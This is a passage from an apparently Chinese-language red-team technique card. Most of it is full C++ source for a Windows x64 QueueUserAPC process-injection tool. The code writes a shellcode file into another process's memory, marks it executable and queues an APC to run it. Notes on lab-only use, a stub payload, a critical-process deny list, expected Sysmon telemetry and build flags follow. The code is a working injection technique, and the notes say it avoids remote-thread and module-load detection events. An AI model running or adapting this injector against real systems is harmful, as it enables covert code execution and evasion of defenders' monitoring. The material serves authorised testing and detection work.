    for (char& c : m) if (c == '\r' || c == '\n') c = ' ';
    auto esc = [](const std::string& s) { std::string o; for (unsigned char c : s) {
        if (c == '"' || c == '\\') { o.push_back('\\'); o.push_back((char)c); }
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof b, "\\u%04x", c); o += b; }
        else o.push_back((char)c); } return o; };
    std::string line = std::string("{\"ts\":\"") + ts + "\",\"level\":\"" + lvl +
        "\",\"component\":\"" + kComp + "\",\"event\":\"" + ev +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + esc(m) + "\"";
    if (!err.empty()) line += ",\"err\":\"" + esc(err) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    line += "}\n";
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fflush(stderr);
}

struct Opt {
    std::string cfg = CSKF_CONFIG_DEFAULT, pid = CSKF_TARGET_PID_DEFAULT, tid = CSKF_TID_DEFAULT;
    std::string sh = CSKF_SHELLCODE_FILE_DEFAULT, lvl = CSKF_LOG_LEVEL_DEFAULT, mode = "rw-then-rx";
    uint32_t wait_ms = 0; bool probe = false, selftest = false;
};
int fatal(int rc, const char* code, const std::string& msg) {
    emit_log("ERROR", "fatal", rc, msg, std::string(code) + ": " + msg); return rc;
}
bool read_env(const char* name, std::string& out) { // 宽字符读环境并转 UTF-8，空值视为未设置
    std::wstring w(4096, L'\0');
    DWORD n = GetEnvironmentVariableW(std::wstring(name).c_str(), &w[0], (DWORD)w.size());
    if (n == 0 || n >= w.size()) return false;
    w.resize(n); return to_utf8(w, out) && !out.empty();
}

// 最小严格 JSON 对象解析器：字符串（含 \uXXXX 与代理对）、数字、布尔、null、数组/对象跳过；
// 检测重复键、尾随逗号与多余内容；非 UTF-8 与 BOM 在读入后先拒绝。
struct JVal { enum K { Str, Num, Other } k = Other; std::string t; };
class JObj {
public:
    JObj(const std::string& s, std::string& e) : s_(s), e_(e) {}
    bool parse(std::map<std::string, JVal>& out) {
        ws(); if (!take('{')) return fail("top level is not object");
        if (take('}')) return true;
        for (;;) {
            std::string k; if (!str(k)) return fail("invalid key");
            if (!seen_.insert(k).second) return fail("duplicate key");
            ws(); if (!take(':')) return fail("expected ':'");
            ws(); JVal v; if (!val(v)) return false; out[k] = v;
            ws(); if (take('}')) break;
            if (!take(',')) return fail("expected ',' or '}'");
        }
        ws(); return p_ == s_.size() ? true : fail("trailing content");
    }
private:
    const std::string& s_; std::string& e_; size_t p_ = 0; std::map<std::string, int> seen_;
    bool fail(const char* m) { e_ = m; return false; }
    void ws() { while (p_ < s_.size() && (s_[p_] == ' ' || s_[p_] == '\t' || s_[p_] == '\r' || s_[p_] == '\n')) ++p_; }
    bool take(char c) { if (p_ < s_.size() && s_[p_] == c) { ++p_; return true; } return false; }
    static void u8(uint32_t c, std::string& o) {
        if (c < 0x80) o.push_back((char)c);
        else if (c < 0x800) { o.push_back((char)(0xC0 | (c >> 6))); o.push_back((char)(0x80 | (c & 0x3F))); }
        else if (c < 0x10000) { o.push_back((char)(0xE0 | (c >> 12))); o.push_back((char)(0x80 | ((c >> 6) & 0x3F))); o.push_back((char)(0x80 | (c & 0x3F))); }
        else { o.push_back((char)(0xF0 | (c >> 18))); o.push_back((char)(0x80 | ((c >> 12) & 0x3F))); o.push_back((char)(0x80 | ((c >> 6) & 0x3F))); o.push_back((char)(0x80 | (c & 0x3F))); }
    }
    bool hex4(uint32_t& c) {
        if (p_ + 4 > s_.size()) return false; c = 0;
        for (int i = 0; i < 4; ++i) {
            char ch = s_[p_++];
            int d = ch >= '0' && ch <= '9' ? ch - '0' : ch >= 'a' && ch <= 'f' ? ch - 'a' + 10 : ch >= 'A' && ch <= 'F' ? ch - 'A' + 10 : -1;
            if (d < 0) return false; c = (c << 4) | (uint32_t)d;
        }
        return true;
    }
    bool str(std::string& o) {
        if (!take('"')) return false; o.clear();
        while (p_ < s_.size()) {
            unsigned char c = (unsigned char)s_[p_++];
            if (c == '"') return true;
            if (c < 0x20) return false; // 未转义控制字符非法
            if (c != '\\') { o.push_back((char)c); continue; }
            if (p_ >= s_.size()) return false;
            char e = s_[p_++];
            switch (e) {
                case '"': case '\\': case '/': o.push_back(e); break;
                case 'b': o.push_back('\b'); break; case 'f': o.push_back('\f'); break;
                case 'n': o.push_back('\n'); break; case 'r': o.push_back('\r'); break;
                case 't': o.push_back('\t'); break;
                case 'u': { uint32_t cp = 0; if (!hex4(cp)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) { // 高代理须紧跟低代理
                        if (p_ + 2 > s_.size() || s_[p_] != '\\' || s_[p_ + 1] != 'u') return false;
                        p_ += 2; uint32_t lo = 0;
                        if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;
                    u8(cp, o); break; }
                default: return false;
            }
        }
        return false;
    }
    bool val(JVal& v) {
        if (p_ >= s_.size()) return false;
        char c = s_[p_];
        if (c == '"') { v.k = JVal::Str; return str(v.t) ? true : fail("invalid string"); }
        if (c == '{' || c == '[') { // 未知嵌套结构按括号深度跳过，同时跳过其中的字符串
            v.k = JVal::Other; char cl = c == '{' ? '}' : ']'; int d = 1; ++p_;
            while (p_ < s_.size() && d > 0) {
                char ch = s_[p_++];
                if (ch == '"') { std::string tmp; if (!str(tmp)) return false; }
                else if (ch == c) ++d; else if (ch == cl) --d;
            }
            return d == 0;
        }
        if (s_.compare(p_, 4, "true") == 0)  { p_ += 4; v.k = JVal::Other; return true; }
        if (s_.compare(p_, 5, "false") == 0) { p_ += 5; v.k = JVal::Other; return true; }
        if (s_.compare(p_, 4, "null") == 0)  { p_ += 4; v.k = JVal::Other; return true; }
        // 数字：[-] int [. frac] [e|E [+|-] exp]；禁止前导零与尾随点
        size_t st = p_; if (s_[p_] == '-') ++p_;
        if (p_ >= s_.size()) return false;
        if (s_[p_] == '0') ++p_;
        else if (s_[p_] >= '1' && s_[p_] <= '9') while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
        else return false;
        if (p_ < s_.size() && s_[p_] == '.') { ++p_; if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
            while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_; }
        if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) { ++p_;
            if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_;
            if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
            while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_; }
        v.k = JVal::Num; v.t = s_.substr(st, p_ - st); return true;
    }
};

// 读文件：先 GetFileSizeEx 限长，再循环读满防短读；allow_missing 仅供默认配置省略。
int read_file(const std::string& path, size_t max_bytes, bool allow_missing,
              bool cfg, std::string& out, std::string& err) {
    std::wstring w;
    if (path.empty() || path.size() > kMaxPath || !to_wide(path, w)) { err = "E_ARG: invalid path"; return 1; }
    HandleCloser h(CreateFileW(w.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_DELETE,
                               nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr));
    if (!h) {
        unsigned long e = GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (allow_missing) { out.clear(); return 0; }
            err = "E_NOT_FOUND: file missing (" + winerr(e) + ")"; return 1;
        }
        if (e == ERROR_ACCESS_DENIED) { err = "E_PERM: read denied (" + winerr(e) + ")"; return 4; }
        err = "E_INTERNAL: CreateFileW failed (" + winerr(e) + ")"; return 2;
    }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h.get(), &sz) || sz.QuadPart <= 0 || (uint64_t)sz.QuadPart > max_bytes) {
        err = cfg ? "E_JSON: config size invalid or exceeds 1 MiB" : "E_VERIFY: payload must be 1 B..16 MiB";
        return 3;
    }
    out.resize((size_t)sz.QuadPart);
    size_t got = 0;
    while (got < out.size()) {
        DWORD n = 0;
        if (!ReadFile(h.get(), &out[got], (DWORD)std::min<size_t>(65536, out.size() - got), &n, nullptr) || n == 0) {
            out.clear(); err = "E_INTERNAL: read I/O error or truncated"; return 2;
        }
        got += n;
    }
    return 0;
}

int load_json(const std::string& path, bool explicit_cfg, bool& found,
              std::map<std::string, JVal>& fields, std::string& err) {
    found = false;
    std::string text;
    int rc = read_file(path, kMaxCfg, !explicit_cfg, true, text, err);
    if (rc != 0 || text.empty()) return rc; // 默认配置不存在时跳过文件层
    found = true;
    if (text.size() >= 3 && (unsigned char)text[0] == 0xEF && (unsigned char)text[1] == 0xBB && (unsigned char)text[2] == 0xBF) {
        err = "E_JSON: UTF-8 BOM is not allowed"; return 3;
    }
    if (!valid_utf8(text)) { err = "E_JSON: config is not valid UTF-8"; return 3; }
    std::string perr;
    if (!JObj(text, perr).parse(fields)) { err = "E_JSON: " + perr; return 3; }
    return 0;
}

int parse_cli(int argc, wchar_t** argv, Opt& o) {
    for (int i = 1; i < argc; ++i) {
        std::string a;
        if (!to_utf8(argv[i], a)) return fatal(1, "E_ARG", "CLI argument is not valid UTF-16");
        if (a == "--help") {
            std::printf("QueueUserAPC injection card (R-C2X-17), x64 only, authorized lab use only.\n"
                        "Usage: QueueUserAPC.exe [--config PATH] [--pid PID] [--tid TID] [--shellcode PATH]\n"
                        "       [--log-level LEVEL] [--mode rwx|rw-then-rx] [--wait-ms MS]\n"
                        "       [--probe-alertable] [--selftest] [--help]\n");
            return 100; // 由 wmain 转成退出码 0
        }
        if (a == "--probe-alertable") { o.probe = true; continue; }
        if (a == "--selftest") { o.selftest = true; continue; }
        std::string* dst = nullptr;
        if (a == "--config") dst = &o.cfg;
        else if (a == "--pid") dst = &o.pid;
        else if (a == "--tid") dst = &o.tid;
        else if (a == "--shellcode") dst = &o.sh;
        else if (a == "--log-level") dst = &o.lvl;
        else if (a == "--mode") dst = &o.mode;
        else if (a == "--wait-ms") {
            std::string v;
            if (i + 1 >= argc || !to_utf8(argv[++i], v)) return fatal(1, "E_ARG", "--wait-ms missing or invalid");
            uint32_t ms = 0;
            if (!u32(v, ms) || ms > 600000) return fatal(1, "E_ARG", "--wait-ms must be decimal 0..600000");
            o.wait_ms = ms; continue;
        } else return fatal(1, "E_ARG", "unknown argument: " + a);
        if (i + 1 >= argc || !to_utf8(argv[++i], *dst)) return fatal(1, "E_ARG", "missing value for " + a);
    }
    return 0;
}

// 四层合并：CLI > CSKF_* > JSON > 宏默认；CLI 数字错归 E_ARG(1)，环境/JSON 数字错归 E_VERIFY(3)。
int merge_config(int argc, wchar_t** argv, Opt& o, int& unknown) {
    unknown = 0;
    int pr = parse_cli(argc, argv, o); if (pr != 0) return pr;
    bool cli_cfg = false;
    for (int i = 1; i < argc; ++i) { std::string a; if (to_utf8(argv[i], a) && a == "--config") cli_cfg = true; }
    std::string ev;
    if (!cli_cfg && read_env("CSKF_CONFIG", ev)) o.cfg = ev; // CLI 优先于环境变量
    bool explicit_cfg = cli_cfg || !ev.empty();
    std::map<std::string, JVal> f; bool found = false; std::string err;
    int rc = load_json(o.cfg, explicit_cfg, found, f, err);
    if (rc != 0) { emit_log("ERROR", "config.load", rc, "config load failed", err); return rc; }
    if (found) {
        static const char* known[] = {"target_pid", "tid", "shellcode_file", "log_level"};
        for (const auto& kv : f)
            if (std::find(std::begin(known), std::end(known), kv.first.c_str()) == std::end(known)) ++unknown;
        auto pick = [&](const char* key, std::string& dst, bool num) -> int {
            auto it = f.find(key); if (it == f.end()) return 0;
            uint32_t tmp = 0;
            if (it->second.k != (num ? JVal::Num : JVal::Str) || (num && !u32(it->second.t, tmp))) {
                emit_log("ERROR", "config.load", 3, "JSON field type mismatch",
                         std::string("E_VERIFY: JSON field ") + key + " type mismatch");
                return 3;
            }
            dst = it->second.t; return 0;
        };
        if ((rc = pick("target_pid", o.pid, true)) || (rc = pick("tid", o.tid, true)) ||
            (rc = pick("shellcode_file", o.sh, false)) || (rc = pick("log_level", o.lvl, false))) return rc;
    }
    uint32_t chk = 0; // D02 第 3.2 节：环境变量数字解析失败归 E_VERIFY(3)
    if (read_env("CSKF_TARGET_PID", ev)) { o.pid = ev; if (!u32(ev, chk)) return fatal(3, "E_VERIFY", "CSKF_TARGET_PID is not uint32"); }
    if (read_env("CSKF_TID", ev)) { o.tid = ev; if (!u32(ev, chk)) return fatal(3, "E_VERIFY", "CSKF_TID is not uint32"); }
    if (read_env("CSKF_SHELLCODE_FILE", ev)) o.sh = ev;
    if (read_env("CSKF_LOG_LEVEL", ev)) o.lvl = ev;
    return 0;
}

int validate(const Opt& o) {
    uint32_t p = 0, t = 0;
    if (!u32(o.pid, p) || p == 0 || p == 4 || p == GetCurrentProcessId())
        return fatal(1, "E_ARG", "invalid target_pid: exclude 0, 4, self");
    if (!u32(o.tid, t) || t == 0 || t == GetCurrentThreadId())
        return fatal(1, "E_ARG", "invalid tid: exclude 0, self");
    if (o.sh.empty() || o.sh.size() > kMaxPath || !valid_utf8(o.sh) ||
        o.cfg.empty() || o.cfg.size() > kMaxPath || !valid_utf8(o.cfg))
        return fatal(1, "E_ARG", "invalid path length or UTF-8");
    if (level_of(o.lvl) < 0) return fatal(1, "E_ARG", "invalid log_level enum");
    if (o.mode != "rw-then-rx" && o.mode != "rwx") return fatal(1, "E_ARG", "--mode must be rw-then-rx or rwx");
    return 0;
}

// 安全护栏：仅按映像基名拒绝系统关键进程；日志只记基名，不记完整路径。
bool critical_image(const std::string& base) {
    std::string low = base;
    std::transform(low.begin(), low.end(), low.begin(), [](unsigned char c) { return (char)std::tolower(c); });
    static const char* deny[] = {"system", "smss.exe", "csrss.exe", "wininit.exe", "services.exe",
                                 "lsass.exe", "winlogon.exe", "svchost.exe", "fontdrvhost.exe", "sihost.exe"};
    for (const char* d : deny) if (low == d) return true;
    return false;
}
std::string base_name(const std::wstring& full) {
    size_t pos = full.find_last_of(L"\\/");
    std::string ascii;
    if (!to_utf8(pos == std::wstring::npos ? full : full.substr(pos + 1), ascii) || ascii.empty()) return "<non-ascii>";
    return ascii;
}
// IsWow64Process2：非 WOW64 时 pProcessMachine=UNKNOWN，有效架构由 pNativeMachine 给出。
bool amd64(HANDLE h, USHORT& pm, USHORT& nm) {
    if (!IsWow64Process2(h, &pm, &nm)) return false;
    return (pm == IMAGE_FILE_MACHINE_UNKNOWN ? nm : pm) == IMAGE_FILE_MACHINE_AMD64;
}

// 可选的可告警性弱提示：采样 RIP 是否靠近可告警等待 API 入口；无法从 RIP 判定 bAlertable。
void probe_alertability(HANDLE ht) {
    struct W { const wchar_t* dll; const char* fn; };
    static const W apis[] = {
        {L"ntdll.dll", "NtDelayExecution"}, {L"ntdll.dll", "NtWaitForSingleObject"},
        {L"ntdll.dll", "NtWaitForMultipleObjects"}, {L"ntdll.dll", "NtTestAlert"},
        {L"kernel32.dll", "SleepEx"}, {L"kernel32.dll", "WaitForSingleObjectEx"},
        {L"kernel32.dll", "WaitForMultipleObjectsEx"}, {L"kernel32.dll", "SignalObjectAndWait"},
        {L"user32.dll", "MsgWaitForMultipleObjectsEx"}
    };
    std::vector<uintptr_t> addrs;
    for (const auto& a : apis) if (HMODULE m = GetModuleHandleW(a.dll))
        if (FARPROC p = GetProcAddress(m, a.fn)) addrs.push_back((uintptr_t)p);
    CONTEXT ctx{}; ctx.ContextFlags = CONTEXT_CONTROL; // x64 下包含 Rip；需 THREAD_GET_CONTEXT
    if (!GetThreadContext(ht, &ctx)) {
        emit_log("WARN", "thread.probe", 0, "heuristic alertability probe failed (running thread snapshot unavailable)",
                 "E_INTERNAL: GetThreadContext failed (" + winerr(GetLastError()) + ")");
        return;
    }
    uintptr_t rip = (uintptr_t)ctx.Rip; bool near = false;
    for (uintptr_t a : addrs) if (((rip > a) ? rip - a : a - rip) <= 0x200) { near = true; break; } // ±512 B 窗口
    emit_log(near ? "INFO" : "WARN", "thread.probe", 0,
             "heuristic alertability probe: rip=" + hex(rip) + " near_wait_api=" + (near ? "1" : "0") +
             " (hint only; bAlertable and APC delivery not proven)");
}
// MEM_RELEASE 时 dwSize 必须为 0 且 lpAddress 为 VirtualAllocEx 原基址。
int free_remote(HANDLE hp, LPVOID base, int primary_rc) {
    if (!base) return primary_rc;
    if (VirtualFreeEx(hp, base, 0, MEM_RELEASE)) {
        emit_log("INFO", "cleanup.freed", 0, "remote allocation released with MEM_RELEASE"); return primary_rc;
    }
    unsigned long e = GetLastError(); DWORD code = 0;
    bool gone = GetExitCodeProcess(hp, &code) && code != STILL_ACTIVE;
    std::string err = "E_INTERNAL: VirtualFreeEx failed (" + winerr(e) + ")";
    if (gone) { emit_log("WARN", "cleanup.freed", 0, "release failed because target already exited", err); return primary_rc; }
    emit_log("ERROR", "cleanup.fail", 2, "remote allocation still present in live target", err);
    return primary_rc == 0 ? 2 : primary_rc;
}

int run_inject(const Opt& o, const std::vector<uint8_t>& payload) {
    uint32_t pid = 0, tid = 0; u32(o.pid, pid); u32(o.tid, tid);
    // 1) OpenProcess：0x1000(QUERY_LIMITED_INFORMATION) | 0x8(VM_OPERATION) | 0x20(VM_WRITE)=0x1028。
    //    不请求 PROCESS_CREATE_THREAD(0x2)：本链不创建远程线程，是 Sysmon 10 判读的关键差异。
    HandleCloser hp(OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_WRITE, FALSE, pid));
    if (!hp) {
        unsigned long e = GetLastError();
        int rc = e == ERROR_ACCESS_DENIED ? 4 : (e == ERROR_INVALID_PARAMETER ? 1 : 2);
        emit_log("ERROR", "openprocess.fail", rc, "OpenProcess failed",
                 std::string(rc == 4 ? "E_PERM" : rc == 1 ? "E_ARG" : "E_INTERNAL") + ": OpenProcess (" + winerr(e) + ")");
        return rc;
    }
    emit_log("INFO", "openprocess.ok", 0, "target process opened with minimal access 0x1028");

    // 2) 护栏：查询映像并拒绝系统关键进程。
    std::wstring img(32768, L'\0'); DWORD ilen = (DWORD)img.size();
    if (!QueryFullProcessImageNameW(hp.get(), 0, &img[0], &ilen)) {
        unsigned long e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
        emit_log("ERROR", "guard.critical", rc, "cannot verify target image name",
                 std::string(rc == 4 ? "E_PERM" : "E_INTERNAL") + ": QueryFullProcessImageNameW (" + winerr(e) + ")");
        return rc;
    }
    img.resize(ilen);
    std::string bname = base_name(img);
    if (critical_image(bname)) {
        emit_log("ERROR", "guard.critical", 1, "refused system critical process: " + bname, "E_ARG: critical process deny list");
        return 1;
    }

    // 3) 位数校验：注入端与目标有效机器类型都须为 AMD64(0x8664)。
    USHORT spm = 0, snm = 0, tpm = 0, tnm = 0;
    if (!amd64(GetCurrentProcess(), spm, snm) || !amd64(hp.get(), tpm, tnm)) {
        unsigned long e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
        emit_log("ERROR", "arch.fail", rc, "IsWow64Process2 failed",
                 std::string(rc == 4 ? "E_PERM" : "E_INTERNAL") + ": IsWow64Process2 (" + winerr(e) + ")");
        return rc;
    }
    USHORT se = spm == IMAGE_FILE_MACHINE_UNKNOWN ? snm : spm, te = tpm == IMAGE_FILE_MACHINE_UNKNOWN ? tnm : tpm;
    if (se != IMAGE_FILE_MACHINE_AMD64 || te != IMAGE_FILE_MACHINE_AMD64) {
        emit_log("ERROR", "arch.fail", 3, "architecture mismatch: self=" + hex(se) + " target=" + hex(te) + " (expected 0x8664)",
                 "E_VERIFY: x64-to-x64 only"); return 3;
    }
    emit_log("INFO", "arch.ok", 0, "architecture matched: self=" + hex(se) + " target=" + hex(te));

    // 4) OpenThread：最小 0x810 = THREAD_SET_CONTEXT(0x10) | THREAD_QUERY_LIMITED_INFORMATION(0x800)。
    //    QueueUserAPC 只要求 THREAD_SET_CONTEXT；其余位供归属校验、可选探测与等待。
    DWORD ta = THREAD_SET_CONTEXT | THREAD_QUERY_LIMITED_INFORMATION;
    if (o.probe) ta |= THREAD_GET_CONTEXT | THREAD_QUERY_INFORMATION;
    if (o.wait_ms > 0) ta |= SYNCHRONIZE;
    HandleCloser ht(OpenThread(ta, FALSE, tid));
    if (!ht) {
        unsigned long e = GetLastError();
        int rc = e == ERROR_ACCESS_DENIED ? 4 : (e == ERROR_INVALID_HANDLE ? 1 : 2);
        emit_log("ERROR", "openthread.fail", rc, "OpenThread failed",
                 std::string(rc == 4 ? "E_PERM" : rc == 1 ? "E_NOT_FOUND" : "E_INTERNAL") + ": OpenThread (" + winerr(e) + ")");
        return rc;
    }
    emit_log("INFO", "openthread.ok", 0, "target thread opened: tid=" + std::to_string(tid) + " access=" + hex(ta));
    DWORD owner = GetProcessIdOfThread(ht.get()); // 防 TID 复用排错线程
    if (owner == 0 || owner != pid) {
        emit_log("ERROR", "thread.pid_mismatch", 3,
                 "thread owner pid=" + std::to_string(owner) + " != target pid=" + std::to_string(pid),
                 "E_VERIFY: TID does not belong to TARGET_PID"); return 3;
    }
    if (o.probe) probe_alertability(ht.get());

    // 5) 分配并写入。默认 rw-then-rx 先 PAGE_READWRITE(0x04)；rwx 一次给 RWX(0x40) 作对照。
    bool rwx = (o.mode == "rwx");
    DWORD init = rwx ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;
    LPVOID base = VirtualAllocEx(hp.get(), nullptr, payload.size(), MEM_COMMIT | MEM_RESERVE, init);
    if (!base) {
        unsigned long e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
        emit_log("ERROR", "alloc.fail", rc, "VirtualAllocEx failed",
                 std::string(rc == 4 ? "E_PERM" : "E_INTERNAL") + ": VirtualAllocEx (" + winerr(e) + ")");
        return rc;
    }
    emit_log("INFO", "alloc.ok", 0, "remote memory allocated: base=" + hex((uintptr_t)base) +
             " protect=" + (rwx ? "PAGE_EXECUTE_READWRITE (0x40)" : "PAGE_READWRITE (0x04)") +
             " size=" + std::to_string(payload.size()));
    SIZE_T written = 0;
    if (!WriteProcessMemory(hp.get(), base, payload.data(), payload.size(), &written)) {
        unsigned long e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
        emit_log("ERROR", "write.fail", rc, "WriteProcessMemory failed",
                 std::string(rc == 4 ? "E_PERM" : "E_INTERNAL") + ": WriteProcessMemory (" + winerr(e) + ")",
                 (long long)written);
        return free_remote(hp.get(), base, rc);
    }
    if (written != payload.size()) {
        emit_log("ERROR", "write.fail", 3, "WriteProcessMemory short write", "E_VERIFY: written != payload size", (long long)written);
        return free_remote(hp.get(), base, 3);
    }
    emit_log("INFO", "write.ok", 0, "payload written to remote allocation", "", (long long)written);

    // 6) rw-then-rx：改 PAGE_EXECUTE_READ(0x20) 并取回旧保护；失败则释放页，不在 RW 页入队。
    if (!rwx) {
        DWORD oldp = 0;
        if (!VirtualProtectEx(hp.get(), base, payload.size(), PAGE_EXECUTE_READ, &oldp)) {
            unsigned long e = GetLastError(); int rc = e == ERROR_ACCESS_DENIED ? 4 : 2;
            emit_log("ERROR", "protect.fail", rc, "VirtualProtectEx failed",
                     std::string(rc == 4 ? "E_PERM" : "E_INTERNAL") + ": VirtualProtectEx (" + winerr(e) + ")");
            return free_remote(hp.get(), base, rc);
        }
        emit_log("INFO", "protect.ok", 0, "remote protection changed: old=" + hex(oldp) + " new=0x20 (PAGE_EXECUTE_READ)");
    } else emit_log("INFO", "protect.skip", 0, "rwx mode: no VirtualProtectEx call");
    // 修改/生成代码后刷新目标指令缓存；失败仅告警，不中止入队。
    if (!FlushInstructionCache(hp.get(), base, payload.size()))
        emit_log("WARN", "flush.warn", 0, "FlushInstructionCache failed; continuing",
                 "E_INTERNAL: FlushInstructionCache failed (" + winerr(GetLastError()) + ")");
    else emit_log("INFO", "flush.ok", 0, "instruction cache flushed in target");

    // 7) 排队用户态 APC：pfnAPC=远程基址，dwData=远程基址（x64 下 rcx=dwData）。
    //    返回非 0 只表示入队；目标线程下次进入可告警等待时按 FIFO 投递。
    //    经 ULONG_PTR 中转，避免对象指针直接 reinterpret_cast 为函数指针的告警。
    ULONG_PTR routine = (ULONG_PTR)base;
    if (!QueueUserAPC((PAPCFUNC)routine, ht.get(), routine)) {
        unsigned long e = GetLastError();
        int rc = e == ERROR_ACCESS_DENIED ? 4 : (e == ERROR_INVALID_HANDLE ? 1 : 2);
        emit_log("ERROR", "apc.queue_fail", rc, "QueueUserAPC failed",
                 std::string(rc == 4 ? "E_PERM" : rc == 1 ? "E_NOT_FOUND" : "E_INTERNAL") +
                 ": QueueUserAPC (" + winerr(e) + ")");
        return free_remote(hp.get(), base, rc);
    }
    // 成功入队后绝不能 VirtualFreeEx：APC 尚未执行，释放会让目标线程取指崩溃。
    // 有意保留远程页至测试进程终止，句柄由 HandleCloser 析构关闭。
    emit_log("INFO", "apc.queued", 0, "user APC queued: tid=" + std::to_string(tid) +
             " routine=" + hex(routine) + " dwData=" + hex(routine) + " (queued, not executed)");
    emit_log("WARN", "cleanup.keep", 0, "remote allocation intentionally retained until APC delivery; terminate test target to reclaim");

    // 8) 可选等待/状态判读：等待的是目标线程对象是否终止，不是 APC 完成事件；
    //    WAIT_TIMEOUT 在入队已成功的语义下不构成失败，程序仍退出 0。
    if (o.wait_ms > 0) {
        DWORD wr = WaitForSingleObject(ht.get(), o.wait_ms);
        if (wr == WAIT_OBJECT_0) {
            DWORD code = 0;
            if (GetExitCodeThread(ht.get(), &code))
                emit_log(code != 0 ? "WARN" : "INFO", "thread.exited", 0,
                         "target thread exited after queue: code=" + hex(code) +
                         " (cannot distinguish normal exit from APC crash)");
            else emit_log("WARN", "thread.exited", 0, "thread signaled but GetExitCodeThread failed",
                          "E_INTERNAL: GetExitCodeThread failed (" + winerr(GetLastError()) + ")");
        } else if (wr == WAIT_TIMEOUT) {
            emit_log("WARN", "apc.wait_timeout", 0,
                     "target thread still alive after wait: APC may not have been delivered (check alertable wait state on target)");
        } else {
            emit_log("WARN", "apc.wait_failed", 0, "WaitForSingleObject failed; queue already succeeded",
                     "E_INTERNAL: WaitForSingleObject failed (" + winerr(GetLastError()) + ")");
        }
    }
    return 0; // E_OK
}
} // namespace

int wmain(int argc, wchar_t** argv) {
    _setmode(_fileno(stderr), _O_BINARY); // JSON Lines 行尾严格为 \n，不做 \r\n 转换
    Opt o; int unknown = 0;
    int rc = merge_config(argc, argv, o, unknown);
    if (rc == 100) return 0; // --help 已打印用法，按 E_OK 退出
    if (rc != 0) return rc;
    g_min_level = level_of(o.lvl);
    emit_log("INFO", "config.load", 0, "loading config");
    emit_log("INFO", "config.loaded", 0, "config loaded: pid=" + o.pid + " tid=" + o.tid +
             " mode=" + o.mode + " wait_ms=" + std::to_string(o.wait_ms) +
             " probe=" + (o.probe ? "1" : "0") + " log_level=" + o.lvl + " payload=" + o.sh);
    if (unknown > 0) emit_log("WARN", "config.unknown", 0, "ignored unknown JSON fields: count=" + std::to_string(unknown));
    rc = validate(o); if (rc != 0) return rc;

    std::string raw, err;
    rc = read_file(o.sh, kMaxPayload, false, false, raw, err);
    if (rc != 0) { emit_log("ERROR", "payload.load", rc, "payload load failed", err); return rc; }
    std::vector<uint8_t> payload(raw.begin(), raw.end());
    emit_log("INFO", "payload.loaded", 0, "shellcode loaded: " + std::to_string(payload.size()) + " bytes",
             "", (long long)payload.size());
    if (o.selftest) {
        emit_log("INFO", "selftest.begin", 0, "offline self-test: no process/thread access");
        emit_log("INFO", "selftest.log", 0, std::string("sample jsonl line for pid=") + o.pid + " tid=" + o.tid +
                 " payload_bytes=" + std::to_string(payload.size()));
        emit_log("INFO", "selftest.ok", 0, "offline self-test passed");
        return 0;
    }
    try { return run_inject(o, payload); }
    catch (const std::exception& e) {
        emit_log("ERROR", "fatal", 2, std::string("unexpected exception: ") + e.what(), "E_INTERNAL: exception"); return 2;
    } catch (...) {
        emit_log("ERROR", "fatal", 2, "unexpected non-standard exception", "E_INTERNAL: exception"); return 2;
    }
}
```
条件：仅在已授权隔离靶场、自有测试虚拟机或自有测试进程使用；运行前用 `Get-Process -Id <TARGET_PID>` 确认目标是自建测试进程，确认 `<TID>` 是该进程内会周期性进入可告警等待的线程，确认 `<SHELLCODE_FILE>` 是自备无害桩（如 `31 C0 C3`）；不得对系统关键进程、第三方进程、生产主机或他人设备运行，不得把真实 C2 shellcode 放入 `<SHELLCODE_FILE>`。
检测/噪声：一次入队产生 `OpenProcess`（Sysmon 10，`GrantedAccess=0x1028`）、`OpenThread`（`THREAD_SET_CONTEXT`）、`VirtualAllocEx`/`WriteProcessMemory` 与可选 `VirtualProtectEx`，**不产生** Sysmon 8（无远程线程）与 Sysmon 7（无模块加载）；程序自身只读桩文件与写 `stderr` 日志；成功时远程私有可执行页有意保留至目标退出。具体观测见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 QueueUserAPC注入.cpp kernel32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；输出 `QueueUserAPC注入.exe`，编译产物不提交；编译宏覆盖示例 `/DCSKF_TARGET_PID_DEFAULT=\"1234\" /DCSKF_TID_DEFAULT=\"4321\" /DCSKF_SHELLCODE_FILE_DEFAULT=\"C:\\CSKF\\lab\\stub.bin\"`）。

## 预期行为与失败分支

